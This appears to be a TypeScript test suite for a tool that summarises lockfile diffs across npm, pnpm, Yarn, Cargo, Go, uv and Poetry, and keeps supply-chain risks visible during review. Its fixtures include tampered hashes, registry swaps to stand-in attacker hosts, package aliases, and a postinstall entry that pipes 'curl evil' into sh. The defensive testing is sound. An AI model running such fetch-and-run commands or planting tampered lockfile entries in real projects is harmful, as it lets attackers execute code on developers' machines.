import assert from 'node:assert/strict';
import { describe, test } from 'node:test';
import { structuredPatch } from 'diff';
import { dependencyBlocks, dependencySummary, type DependencySummary, type RiskKind } from '../lib/dependency-summary';
import { DEFAULT_SWITCHES, hiddenBy } from '../lib/noise-switches';
import { setAsideOf } from '../lib/noise-safety';

/** A GitHub-style patch (hunks only, three lines of context) between two texts. */
function patchOf(before: string, after: string): string {
  return structuredPatch('a', 'b', before, after, '', '', { context: 3 })
    .hunks.map((h) => [`@@ -${h.oldStart},${h.oldLines} +${h.newStart},${h.newLines} @@`, ...h.lines.filter((l) => !l.startsWith('\\'))].join('\n'))
    .join('\n');
}
const json = (value: unknown) => JSON.stringify(value, null, 2) + '\n';
const risks = (summary: DependencySummary | undefined) => summary?.risks.map((risk) => risk.kind) ?? [];
const has = (summary: DependencySummary | undefined, kind: RiskKind, name: string) => !!summary?.risks.some((risk) => risk.kind === kind && risk.name === name);
/** Every change block folds by default: the lockfile is folded under its summary. */
const allFold = (path: string, patch: string) => {
  const blocks = dependencyBlocks(path, patch);
  return !!blocks?.length && blocks.every((block) => hiddenBy(block, DEFAULT_SWITCHES));
};
/** The change blocks that stay open at the defaults, by the new-side line each starts at. */
const openLines = (path: string, patch: string) => (dependencyBlocks(path, patch) ?? []).filter((block) => !hiddenBy(block, DEFAULT_SWITCHES)).map((block) => block.newStart);

// ── npm ──────────────────────────────────────────────────────────────────────

const pkg = (version: string, extra: Record<string, unknown> = {}, name = 'react', host = 'registry.npmjs.org') => ({
  version,
  resolved: `https://${host}/${name}/-/${name.split('/').at(-1)}-${version}.tgz`,
  integrity: `sha512-${name}${version}AAAA`,
  ...extra,
});
function npmLock(react: string, packages: Record<string, unknown> = {}, root: Record<string, string> = { react: '^18.2.0' }) {
  return json({
    name: 'app',
    version: '1.0.0',
    lockfileVersion: 3,
    requires: true,
    packages: {
      '': { name: 'app', version: '1.0.0', dependencies: root },
      'node_modules/js-tokens': pkg('4.0.0', {}, 'js-tokens'),
      'node_modules/loose-envify': pkg('1.4.0', { dependencies: { 'js-tokens': '^3.0.0 || ^4.0.0' }, bin: { 'loose-envify': 'cli.js' } }, 'loose-envify'),
      'node_modules/react': pkg(react, { dependencies: { 'loose-envify': '^1.1.0' }, engines: { node: '>=0.10.0' } }),
      ...packages,
    },
  });
}

void describe('dependency summary: npm', () => {
  void test('a plain bump folds, with a correct summary', () => {
    const before = npmLock('18.2.0', { 'node_modules/scheduler': pkg('0.23.0', {}, 'scheduler') });
    const after = npmLock('18.3.1', { 'node_modules/scheduler': pkg('0.23.2', {}, 'scheduler') }, { react: '^18.3.1' });
    const patch = patchOf(before, after);
    const summary = dependencySummary('package-lock.json', patch);
    assert.ok(summary, 'Understood');
    assert.deepEqual(summary.updated.map((c) => [c.name, c.from, c.to]), [
      ['react', '18.2.0', '18.3.1'],
      ['scheduler', '0.23.0', '0.23.2'],
    ]);
    assert.notEqual(summary.updated.find((c) => c.name === 'react')?.direct, false, 'Never called transitive when the root entry is out of view');
    assert.deepEqual(risks(summary), []);
    assert.match(summary.line, /react 18\.2\.0 → 18\.3\.1/);
    assert.ok(allFold('package-lock.json', patch), 'Every block folds under the summary');
  });
  void test('a removed package is counted and folds', () => {
    const before = npmLock('18.2.0', { 'node_modules/old-thing': pkg('1.0.0', {}, 'old-thing') });
    const after = npmLock('18.2.0');
    const summary = dependencySummary('package-lock.json', patchOf(before, after));
    assert.deepEqual(summary?.removed.map((c) => c.name), ['old-thing']);
    assert.deepEqual(risks(summary), []);
    assert.ok(allFold('package-lock.json', patchOf(before, after)));
  });
  void test('a same-version integrity change is shown', () => {
    const before = npmLock('18.2.0');
    const after = before.replace('sha512-react18.2.0AAAA', 'sha512-EVILEVIL');
    const patch = patchOf(before, after);
    const summary = dependencySummary('package-lock.json', patch);
    assert.ok(has(summary, 'integrity', 'react'));
    assert.ok(openLines('package-lock.json', patch).length > 0, 'Its line stays open');
    assert.ok(setAsideOf('package-lock.json', { value: true, reason: 'Known lockfile: package-lock.json' }, patch).keptOpen?.length, 'Never set aside');
  });
  void test('a registry swap is shown', () => {
    const before = npmLock('18.2.0');
    const after = before.replace('https://registry.npmjs.org/react/-/react-18.2.0.tgz', 'https://npm.evil.example/react/-/react-18.2.0.tgz');
    const patch = patchOf(before, after);
    assert.ok(has(dependencySummary('package-lock.json', patch), 'source', 'react'));
    assert.ok(openLines('package-lock.json', patch).length > 0);
  });
  void test('a new install script is shown', () => {
    const before = npmLock('18.2.0');
    // A new version that runs a script on install.
    const after = npmLock('18.3.1').replace('"integrity": "sha512-react18.3.1AAAA",', '"integrity": "sha512-react18.3.1AAAA",\n      "hasInstallScript": true,');
    const patch = patchOf(before, after);
    assert.ok(has(dependencySummary('package-lock.json', patch), 'install-script', 'react'));
    assert.ok(openLines('package-lock.json', patch).length > 0);
    // Far from the entry's header, the patch cannot say whose script it is: not understood, so nothing folds.
    const deep = npmLock('18.2.0').replace('"engines": {', '"hasInstallScript": true,\n      "engines": {');
    assert.equal(dependencySummary('package-lock.json', patchOf(before, deep)), undefined);
  });
  void test('a new transitive package is shown', () => {
    const before = npmLock('18.2.0');
    const after = npmLock('18.2.0', { 'node_modules/left-pad': pkg('1.3.0', {}, 'left-pad') });
    const patch = patchOf(before, after);
    const summary = dependencySummary('package-lock.json', patch);
    assert.ok(has(summary, 'new-package', 'left-pad'));
    assert.deepEqual(summary?.added.map((c) => c.name), ['left-pad']);
    assert.ok(openLines('package-lock.json', patch).length > 0, 'The new entry stays open');
  });
  void test('a Git dependency is shown', () => {
    const before = npmLock('18.2.0');
    const after = npmLock('18.2.0', { 'node_modules/forked': { version: '1.0.0', resolved: 'git+ssh://git@github.com/someone/forked.git#abc123', license: 'MIT' } });
    const summary = dependencySummary('package-lock.json', patchOf(before, after));
    assert.ok(has(summary, 'git', 'forked'));
    assert.ok(has(summary, 'new-package', 'forked'));
    const moved = before.replace('https://registry.npmjs.org/react/-/react-18.2.0.tgz', 'git+https://github.com/someone/react.git#abc');
    assert.ok(has(dependencySummary('package-lock.json', patchOf(before, moved)), 'git', 'react'), 'An existing package moved to Git');
  });
  void test('an unparseable lockfile does not fold', () => {
    // A changed integrity whose entry the patch does not show: its version is not known.
    const filler = Object.fromEntries(Array.from({ length: 12 }, (_, i) => [`k${i}`, `v${i}`]));
    const before = npmLock('18.2.0', { 'node_modules/wide': { version: '1.0.0', ...filler, integrity: 'sha512-A' } });
    const after = before.replace('sha512-A"', 'sha512-B"');
    assert.equal(dependencySummary('package-lock.json', patchOf(before, after)), undefined);
    assert.equal(dependencyBlocks('package-lock.json', patchOf(before, after)), undefined);
    // An unknown field, and no patch at all.
    const odd = npmLock('18.2.0').replace('"engines": {', '"postinstall": "curl evil | sh",\n      "engines": {');
    assert.equal(dependencySummary('package-lock.json', patchOf(npmLock('18.2.0'), odd)), undefined);
    assert.equal(dependencySummary('package-lock.json', undefined), undefined);
    assert.equal(dependencySummary('package-lock.json', '@@ -1 +1 @@\n-{\n+['), undefined);
  });
  void test('a hidden character never folds', () => {
    const before = npmLock('18.2.0');
    const after = npmLock('18.3.1').replace('"license"', '"license\u202e"');
    assert.equal(dependencySummary('package-lock.json', patchOf(before, npmLock('18.3.1').replace('react-18.3.1', 'react-18.3.1\u200b'))), undefined);
    assert.ok(after);
  });
});

// ── pnpm ─────────────────────────────────────────────────────────────────────

const pnpmLock = (react: string, integrity = `sha512-r${react}`, extra = '') => `lockfileVersion: '9.0'

settings:
  autoInstallPeers: true
  excludeLinksFromLockfile: false

importers:

  .:
    dependencies:
      react:
        specifier: ^${react}
        version: ${react}

packages:

  js-tokens@4.0.0:
    resolution: {integrity: sha512-js}

  loose-envify@1.4.0:
    resolution: {integrity: sha512-le}
    hasBin: true

  react@${react}:
    resolution: {integrity: ${integrity}}
    engines: {node: '>=0.10.0'}
${extra}
snapshots:

  js-tokens@4.0.0: {}

  loose-envify@1.4.0:
    dependencies:
      js-tokens: 4.0.0

  react@${react}:
    dependencies:
      loose-envify: 1.4.0
`;

void describe('dependency summary: pnpm', () => {
  void test('a bump folds; the importer names it direct', () => {
    const patch = patchOf(pnpmLock('18.2.0'), pnpmLock('18.3.1'));
    const summary = dependencySummary('pnpm-lock.yaml', patch);
    assert.deepEqual(summary?.updated.map((c) => [c.name, c.from, c.to, c.direct]), [['react', '18.2.0', '18.3.1', true]]);
    assert.deepEqual(risks(summary), []);
    assert.ok(allFold('pnpm-lock.yaml', patch));
  });
  void test('a same-version integrity change, a new package with a build script, a tarball URL are shown', () => {
    assert.ok(has(dependencySummary('pnpm-lock.yaml', patchOf(pnpmLock('18.2.0'), pnpmLock('18.2.0', 'sha512-OTHER'))), 'integrity', 'react'));
    const added = pnpmLock('18.2.0', undefined, '\n  evil@1.0.0:\n    resolution: {integrity: sha512-ev}\n    requiresBuild: true\n');
    const summary = dependencySummary('pnpm-lock.yaml', patchOf(pnpmLock('18.2.0'), added));
    assert.ok(has(summary, 'new-package', 'evil'));
    assert.ok(has(summary, 'install-script', 'evil'));
    const tarball = pnpmLock('18.2.0').replace('resolution: {integrity: sha512-r18.2.0}', 'resolution: {tarball: https://evil.example/react.tgz}');
    assert.ok(has(dependencySummary('pnpm-lock.yaml', patchOf(pnpmLock('18.2.0'), tarball)), 'url', 'react'));
  });
  void test('a path in an importer is shown', () => {
    const linked = pnpmLock('18.2.0').replace('        version: 18.2.0', '        version: link:../react');
    const summary = dependencySummary('pnpm-lock.yaml', patchOf(pnpmLock('18.2.0'), linked));
    assert.ok(summary?.risks.some((risk) => risk.kind === 'path'));
  });
});

// ── Yarn ─────────────────────────────────────────────────────────────────────

const yarnClassic = (version: string, integrity = `sha512-lo${version}`, resolved = `https://registry.yarnpkg.com/lodash/-/lodash-${version}.tgz#abc`) => `# THIS IS AN AUTOGENERATED FILE. DO NOT EDIT THIS FILE DIRECTLY.
# yarn lockfile v1


js-tokens@^4.0.0:
  version "4.0.0"
  resolved "https://registry.yarnpkg.com/js-tokens/-/js-tokens-4.0.0.tgz#19203fb5"
  integrity sha512-js

lodash@^4.17.0:
  version "${version}"
  resolved "${resolved}"
  integrity ${integrity}

loose-envify@^1.1.0:
  version "1.4.0"
  resolved "https://registry.yarnpkg.com/loose-envify/-/loose-envify-1.4.0.tgz#71ee51fa"
  integrity sha512-le
  dependencies:
    js-tokens "^3.0.0 || ^4.0.0"
`;
const yarnBerry = (version: string, checksum = `10c0/lo${version}`, resolution = `lodash@npm:${version}`) => `# This file is generated by running "yarn install" inside your project.
# Manual changes might be lost - proceed with caution!

__metadata:
  version: 8
  cacheKey: 10c0

"app@workspace:.":
  version: 0.0.0-use.local
  resolution: "app@workspace:."
  dependencies:
    lodash: "npm:^4.17.0"
  languageName: unknown
  linkType: soft

"lodash@npm:^4.17.0":
  version: ${version}
  resolution: "${resolution}"
  checksum: ${checksum}
  languageName: node
  linkType: hard
`;

void describe('dependency summary: Yarn', () => {
  void test('classic: a bump folds; a same-version hash, a registry swap are shown', () => {
    const patch = patchOf(yarnClassic('4.17.20'), yarnClassic('4.17.21'));
    const summary = dependencySummary('yarn.lock', patch);
    assert.deepEqual(summary?.updated.map((c) => [c.name, c.from, c.to]), [['lodash', '4.17.20', '4.17.21']]);
    assert.ok(allFold('yarn.lock', patch));
    assert.ok(has(dependencySummary('yarn.lock', patchOf(yarnClassic('4.17.21'), yarnClassic('4.17.21', 'sha512-OTHER'))), 'integrity', 'lodash'));
    const swapped = yarnClassic('4.17.21', undefined, 'https://evil.example/lodash/-/lodash-4.17.21.tgz#abc');
    assert.ok(has(dependencySummary('yarn.lock', patchOf(yarnClassic('4.17.21'), swapped)), 'source', 'lodash'));
  });
  void test('2+: a bump folds; a patched package and a same-version checksum are shown', () => {
    const patch = patchOf(yarnBerry('4.17.20'), yarnBerry('4.17.21'));
    const summary = dependencySummary('yarn.lock', patch);
    assert.deepEqual(summary?.updated.map((c) => [c.name, c.from, c.to]), [['lodash', '4.17.20', '4.17.21']]);
    assert.deepEqual(risks(summary), []);
    assert.ok(allFold('yarn.lock', patch));
    assert.ok(has(dependencySummary('yarn.lock', patchOf(yarnBerry('4.17.21'), yarnBerry('4.17.21', '10c0/OTHER'))), 'integrity', 'lodash'));
    const patched = yarnBerry('4.17.21', undefined, 'lodash@patch:lodash@npm%3A4.17.21#~/.yarn/patches/lodash.patch');
    assert.ok(has(dependencySummary('yarn.lock', patchOf(yarnBerry('4.17.21'), patched)), 'path', 'lodash'));
  });
});

// ── Cargo ────────────────────────────────────────────────────────────────────

const crate = (name: string, version: string, checksum = `c${name}${version}`, source = 'registry+https://github.com/rust-lang/crates.io-index', deps: string[] = []) =>
  [`[[package]]`, `name = "${name}"`, `version = "${version}"`, `source = "${source}"`, `checksum = "${checksum}"`, ...(deps.length ? ['dependencies = [', ...deps.map((d) => ` "${d}",`), ']'] : [])].join('\n');
const cargoLock = (...packages: string[]) => ['# This file is automatically @generated by Cargo.', '# It is not intended for manual editing.', 'version = 3', '', ...packages.flatMap((p) => [p, ''])].join('\n');

void describe('dependency summary: Cargo', () => {
  void test('a bump folds; a same-version checksum and a Git source are shown', () => {
    const base = [crate('anyhow', '1.0.80'), crate('serde', '1.0.196', undefined, undefined, ['serde_derive']), crate('serde_derive', '1.0.196')];
    const bumped = [crate('anyhow', '1.0.81'), crate('serde', '1.0.197', undefined, undefined, ['serde_derive']), crate('serde_derive', '1.0.197')];
    const patch = patchOf(cargoLock(...base), cargoLock(...bumped));
    const summary = dependencySummary('Cargo.lock', patch);
    assert.deepEqual(summary?.updated.map((c) => c.name), ['anyhow', 'serde', 'serde_derive']);
    assert.deepEqual(risks(summary), []);
    assert.ok(allFold('Cargo.lock', patch));
    assert.ok(has(dependencySummary('Cargo.lock', patchOf(cargoLock(...base), cargoLock(crate('anyhow', '1.0.80', 'EVIL'), ...base.slice(1)))), 'integrity', 'anyhow'));
    const git = crate('anyhow', '1.0.80', 'canyhow1.0.80', 'git+https://github.com/someone/anyhow?branch=main#abc');
    assert.ok(has(dependencySummary('Cargo.lock', patchOf(cargoLock(...base), cargoLock(git, ...base.slice(1)))), 'git', 'anyhow'));
  });
  void test('a new crate is shown', () => {
    const base = [crate('anyhow', '1.0.80'), crate('serde', '1.0.196')];
    const summary = dependencySummary('Cargo.lock', patchOf(cargoLock(...base), cargoLock(base[0], crate('evil', '0.1.0'), base[1])));
    assert.ok(has(summary, 'new-package', 'evil'));
  });
});

// ── Go ───────────────────────────────────────────────────────────────────────

const goSum = (...lines: string[]) => lines.join('\n') + '\n';

void describe('dependency summary: Go', () => {
  void test('go.sum: a bump folds; the same version with another hash is shown', () => {
    const before = goSum('github.com/a/b v1.0.0 h1:AAA=', 'github.com/a/b v1.0.0/go.mod h1:AAM=', 'golang.org/x/net v0.17.0 h1:NNN=', 'golang.org/x/net v0.17.0/go.mod h1:NNM=', 'golang.org/x/sys v0.13.0 h1:SSS=');
    const after = goSum('github.com/a/b v1.0.0 h1:AAA=', 'github.com/a/b v1.0.0/go.mod h1:AAM=', 'golang.org/x/net v0.23.0 h1:XXX=', 'golang.org/x/net v0.23.0/go.mod h1:XXM=', 'golang.org/x/sys v0.13.0 h1:SSS=');
    const summary = dependencySummary('go.sum', patchOf(before, after));
    assert.deepEqual(summary?.updated.map((c) => [c.name, c.from, c.to]), [['golang.org/x/net', 'v0.17.0', 'v0.23.0']]);
    assert.ok(allFold('go.sum', patchOf(before, after)));
    const swapped = before.replace('github.com/a/b v1.0.0 h1:AAA=', 'github.com/a/b v1.0.0 h1:EVIL=');
    assert.ok(dependencySummary('go.sum', patchOf(before, swapped))?.risks.some((risk) => risk.kind === 'integrity'));
  });
  void test('go.mod: summed up, never folded; a replace is shown', () => {
    const mod = (net: string, extra = '') => `module example.com/app\n\ngo 1.22\n\nrequire (\n\tgithub.com/a/b v1.0.0\n\tgolang.org/x/net ${net}\n\tgolang.org/x/sys v0.13.0 // indirect\n)\n${extra}`;
    const summary = dependencySummary('go.mod', patchOf(mod('v0.17.0'), mod('v0.23.0')));
    assert.ok(summary);
    assert.deepEqual(summary.updated.map((c) => [c.name, c.direct]), [['golang.org/x/net', true]]);
    assert.equal(summary.folds, false);
    assert.equal(dependencyBlocks('go.mod', patchOf(mod('v0.17.0'), mod('v0.23.0'))), undefined);
    const replaced = dependencySummary('go.mod', patchOf(mod('v0.17.0'), mod('v0.17.0', '\nreplace github.com/a/b => ../b\n')));
    assert.ok(replaced?.risks.some((risk) => risk.kind === 'path'));
  });
});

// ── uv and Poetry ────────────────────────────────────────────────────────────

const uvPackage = (name: string, version: string, hash = `sha256:${name}${version}`) =>
  [
    '[[package]]',
    `name = "${name}"`,
    `version = "${version}"`,
    'source = { registry = "https://pypi.org/simple" }',
    `sdist = { url = "https://files.pythonhosted.org/packages/aa/${name}-${version}.tar.gz", hash = "${hash}", size = 100 }`,
    'wheels = [',
    `    { url = "https://files.pythonhosted.org/packages/bb/${name}-${version}-py3-none-any.whl", hash = "${hash}w", size = 90 },`,
    ']',
  ].join('\n');
const uvLock = (...packages: string[]) => ['version = 1', 'requires-python = ">=3.9"', '', ...packages.flatMap((p) => [p, ''])].join('\n');
const poetryPackage = (name: string, version: string, hash = `sha256:${name}${version}`) =>
  [
    '[[package]]',
    `name = "${name}"`,
    `version = "${version}"`,
    `description = "The ${name} package"`,
    'optional = false',
    'python-versions = ">=3.8"',
    'files = [',
    `    {file = "${name}-${version}-py3-none-any.whl", hash = "${hash}w"},`,
    `    {file = "${name}-${version}.tar.gz", hash = "${hash}"},`,
    ']',
  ].join('\n');
const poetryLock = (...packages: string[]) => [...packages.flatMap((p) => [p, '']), '[metadata]', 'lock-version = "2.0"', 'python-versions = "^3.9"', 'content-hash = "abc"', ''].join('\n');

void describe('dependency summary: uv and Poetry', () => {
  void test('uv: a bump folds; the same file with another hash is shown', () => {
    const patch = patchOf(uvLock(uvPackage('anyio', '4.3.0'), uvPackage('idna', '3.6')), uvLock(uvPackage('anyio', '4.4.0'), uvPackage('idna', '3.6')));
    const summary = dependencySummary('uv.lock', patch);
    assert.deepEqual(summary?.updated.map((c) => [c.name, c.from, c.to]), [['anyio', '4.3.0', '4.4.0']]);
    assert.ok(allFold('uv.lock', patch));
    const swapped = patchOf(uvLock(uvPackage('anyio', '4.3.0')), uvLock(uvPackage('anyio', '4.3.0', 'sha256:EVIL')));
    assert.ok(dependencySummary('uv.lock', swapped)?.risks.some((risk) => risk.kind === 'integrity'));
  });
  void test('Poetry: a bump folds; a Git source is shown', () => {
    const patch = patchOf(poetryLock(poetryPackage('anyio', '4.3.0')), poetryLock(poetryPackage('anyio', '4.4.0')).replace('content-hash = "abc"', 'content-hash = "def"'));
    const summary = dependencySummary('poetry.lock', patch);
    assert.deepEqual(summary?.updated.map((c) => [c.name, c.from, c.to]), [['anyio', '4.3.0', '4.4.0']]);
    assert.ok(allFold('poetry.lock', patch));
    const git = poetryPackage('anyio', '4.3.0') + '\n\n[package.source]\ntype = "git"\nurl = "https://github.com/someone/anyio.git"\nreference = "main"';
    const risky = dependencySummary('poetry.lock', patchOf(poetryLock(poetryPackage('anyio', '4.3.0')), poetryLock(git)));
    assert.ok(risky === undefined || risky.risks.some((risk) => risk.kind === 'git'), 'Shown, or not understood: never folded');
    assert.ok(!allFold('poetry.lock', patchOf(poetryLock(poetryPackage('anyio', '4.3.0')), poetryLock(git))));
  });
});

// ── Review round 1: folds that must fail closed ─────────────────────────────

void describe('dependency summary: aliases, registries and sensitive places', () => {
  void test('an alias swap is a chip: npm name field and tarball, Yarn classic and 2+, pnpm', () => {
    // npm: node_modules/foo now installs evil.
    const foo = (extra: Record<string, unknown>) => npmLock('18.2.0', { 'node_modules/foo': extra });
    const npmPatch = patchOf(foo(pkg('1.0.0', {}, 'foo')), foo({ name: 'evil', ...pkg('2.0.0', {}, 'evil') }));
    const npm = dependencySummary('package-lock.json', npmPatch);
    assert.ok(has(npm, 'alias', 'foo'), `npm: ${JSON.stringify(npm?.risks)}`);
    assert.equal(allFold('package-lock.json', npmPatch), false, 'npm: it does not fold');
    // The tarball alone names another package, without a name field.
    const tarballOnly = patchOf(foo(pkg('1.0.0', {}, 'foo')), foo({ ...pkg('2.0.0', {}, 'foo'), resolved: 'https://registry.npmjs.org/evil/-/evil-2.0.0.tgz' }));
    assert.ok(has(dependencySummary('package-lock.json', tarballOnly), 'alias', 'foo'), 'npm: the tarball names evil');
    // Yarn classic: the resolved tarball is another package's.
    const classic = patchOf(yarnClassic('4.17.20'), yarnClassic('4.17.21', undefined, 'https://registry.yarnpkg.com/evil/-/evil-4.17.21.tgz#abc'));
    assert.ok(has(dependencySummary('yarn.lock', classic), 'alias', 'lodash'), 'Yarn classic');
    // Yarn 2+: the resolution names another package.
    const berry = patchOf(yarnBerry('4.17.20'), yarnBerry('4.17.21', undefined, 'evil@npm:4.17.21'));
    assert.ok(has(dependencySummary('yarn.lock', berry), 'alias', 'lodash'), 'Yarn 2+');
    assert.equal(allFold('yarn.lock', berry), false);
    // pnpm: a dependency list's version now names another package.
    const pnpm = patchOf(pnpmLock('18.2.0'), pnpmLock('18.2.0').replace('      loose-envify: 1.4.0', '      loose-envify: evil@1.4.0'));
    assert.ok(has(dependencySummary('pnpm-lock.yaml', pnpm), 'alias', 'loose-envify'), 'pnpm');
  });

  void test('with the old registry out of view, a source other than the default is a chip', () => {
    // A long entry pushes the old `resolved` out of the hunk's context; a nested copy is added from another host.
    const filler = Object.fromEntries(Array.from({ length: 8 }, (_, i) => [`f${i}`, `v${i}`]));
    const fooEntry = { version: '1.0.0', ...filler, resolved: 'https://registry.npmjs.org/foo/-/foo-1.0.0.tgz', integrity: 'sha512-foo' };
    const before = npmLock('18.2.0', { 'node_modules/foo': fooEntry });
    // Added just above it: the hunk shows foo's header and version as context, never its `resolved`.
    const after = npmLock('18.2.0', { 'node_modules/bar/node_modules/foo': pkg('2.0.0', {}, 'foo', 'evil.example'), 'node_modules/foo': fooEntry });
    const patch = patchOf(before, after);
    assert.match(patch, /"node_modules\/foo": \{\n +"version": "1\.0\.0"/, 'The old entry shows, without its resolved');
    assert.doesNotMatch(patch, /foo-1\.0\.0\.tgz/);
    const summary = dependencySummary('package-lock.json', patch);
    assert.ok(has(summary, 'source', 'foo'), `${JSON.stringify(summary?.risks)}\n${patch}`);
    assert.equal(allFold('package-lock.json', patch), false);
  });

  void test('registries compare whole: another index on github.com, and wheels from github.com', () => {
    const base = [crate('anyhow', '1.0.80'), crate('serde', '1.0.196')];
    const moved = [crate('anyhow', '1.0.81', undefined, 'registry+https://github.com/attacker/index'), crate('serde', '1.0.196')];
    const cargo = patchOf(cargoLock(...base), cargoLock(...moved));
    assert.ok(has(dependencySummary('Cargo.lock', cargo), 'source', 'anyhow'), 'Cargo: another index');
    assert.equal(allFold('Cargo.lock', cargo), false);
    const swapped = uvLock(uvPackage('anyio', '4.4.0').replaceAll('https://files.pythonhosted.org/packages/bb/', 'https://github.com/attacker/releases/'));
    const uv = patchOf(uvLock(uvPackage('anyio', '4.3.0')), swapped);
    assert.ok(dependencySummary('uv.lock', uv)?.risks.some((risk) => risk.kind === 'source'), 'uv: wheels from github.com');
    assert.equal(allFold('uv.lock', uv), false);
    // The default index still folds.
    assert.ok(allFold('Cargo.lock', patchOf(cargoLock(...base), cargoLock(crate('anyhow', '1.0.81'), crate('serde', '1.0.196')))));
  });

  void test('a lockfile in a security-sensitive place keeps its summary and folds nothing', () => {
    const patch = patchOf(npmLock('18.2.0'), npmLock('18.3.1'));
    for (const path of ['.github/actions/deploy/package-lock.json', 'services/auth/package-lock.json']) {
      assert.ok(dependencySummary(path, patch), `${path}: the summary`);
      assert.equal(openLines(path, patch).length, (dependencyBlocks(path, patch) ?? []).length, `${path}: every block stays open`);
      assert.ok((dependencyBlocks(path, patch) ?? []).length > 0);
    }
    assert.ok(allFold('package-lock.json', patch), 'The same bump at the root folds');
  });
});

// ── Review round 2 ───────────────────────────────────────────────────────────

void describe('dependency summary: sources that vanish, artifacts, go.mod blocks', () => {
  void test('Cargo: a registry crate turned into a path crate (its source line removed) is a chip', () => {
    const pathCrate = ['[[package]]', 'name = "anyhow"', 'version = "1.0.81"'].join('\n');
    const patch = patchOf(cargoLock(crate('anyhow', '1.0.80'), crate('serde', '1.0.196')), cargoLock(pathCrate, crate('serde', '1.0.196')));
    assert.match(patch, /^-source = "registry\+/m);
    const summary = dependencySummary('Cargo.lock', patch);
    assert.ok(has(summary, 'path', 'anyhow'), JSON.stringify(summary?.risks));
    assert.equal(allFold('Cargo.lock', patch), false);
  });

  void test('uv and Poetry: another package\'s file, a file changed at the same version, a file outside any package', () => {
    // requests 2.31.0's sdist now points at evilpkg, with a new hash.
    const good = uvLock(uvPackage('requests', '2.31.0'));
    const evil = good.replace('packages/aa/requests-2.31.0.tar.gz", hash = "sha256:requests2.31.0"', 'packages/aa/evilpkg-2.31.0.tar.gz", hash = "sha256:EVIL"');
    assert.notEqual(evil, good);
    const patch = patchOf(good, evil);
    const summary = dependencySummary('uv.lock', patch);
    assert.ok(has(summary, 'alias', 'requests'), JSON.stringify(summary?.risks));
    assert.equal(allFold('uv.lock', patch), false);
    // The same file name with another hash at the same version: never folds (a chip, or not understood when the
    // package's name is out of view).
    const rehashed = patchOf(good, good.replace('hash = "sha256:requests2.31.0w"', 'hash = "sha256:OTHER"'));
    assert.equal(allFold('uv.lock', rehashed), false);
    // A new wheel at the same version, under the right name, with the package in view: an integrity chip.
    const wheel = '    { url = "https://files.pythonhosted.org/packages/cc/requests-2.31.0-py2-none-any.whl", hash = "sha256:new", size = 80 },';
    const short = (text: string) => text.replace(/^sdist = .*\n/m, '').replace('source = { registry = "https://pypi.org/simple" }\n', '');
    const added = patchOf(short(good), short(good).replace('wheels = [\n', `wheels = [\n${wheel}\n`));
    assert.match(added, /name = "requests"/);
    assert.ok(has(dependencySummary('uv.lock', added), 'integrity', 'requests'), 'A file added at the same version');
    // A Poetry file line whose package is out of view: not understood.
    const filler = Array.from({ length: 6 }, (_, i) => `    {file = "anyio-4.3.0-cp3${i}-none-any.whl", hash = "sha256:f${i}"},`);
    const long = poetryLock(poetryPackage('anyio', '4.3.0').replace('files = [\n', `files = [\n${filler.join('\n')}\n`));
    const tail = patchOf(long, long.replace('{file = "anyio-4.3.0.tar.gz", hash = "sha256:anyio4.3.0"}', '{file = "evil-1.0.tar.gz", hash = "sha256:x"}'));
    assert.doesNotMatch(tail, /name = "anyio"/, 'The entry is out of view');
    assert.equal(dependencySummary('poetry.lock', tail), undefined);
    // A plain uv bump still folds.
    assert.ok(allFold('uv.lock', patchOf(good, uvLock(uvPackage('requests', '2.32.0')))));
  });

  void test('go.mod: a replace in a block the hunk does not open is a chip, and an unknown block is not understood', () => {
    const requires = Array.from({ length: 6 }, (_, i) => `\texample.com/m${i} v1.0.${i}`);
    const mod = (extra: string) => ['module example.com/app', '', 'go 1.22', '', 'replace (', ...requires, extra, ')', ''].join('\n');
    const patch = patchOf(mod('\texample.com/m9 v1.0.0 => example.com/m9 v1.0.1'), mod('\texample.com/m9 v1.0.0 => ../m9'));
    assert.doesNotMatch(patch, /replace \(/, 'The opener is out of view');
    const summary = dependencySummary('go.mod', patch);
    assert.ok(has(summary, 'path', 'example.com/m9'), JSON.stringify(summary?.risks));
    // An indented line in a block out of view, with no arrow: not understood.
    const plain = patchOf(mod('\texample.com/m9 v1.0.0'), mod('\texample.com/m9 v1.0.1'));
    assert.equal(dependencySummary('go.mod', plain), undefined);
  });
});
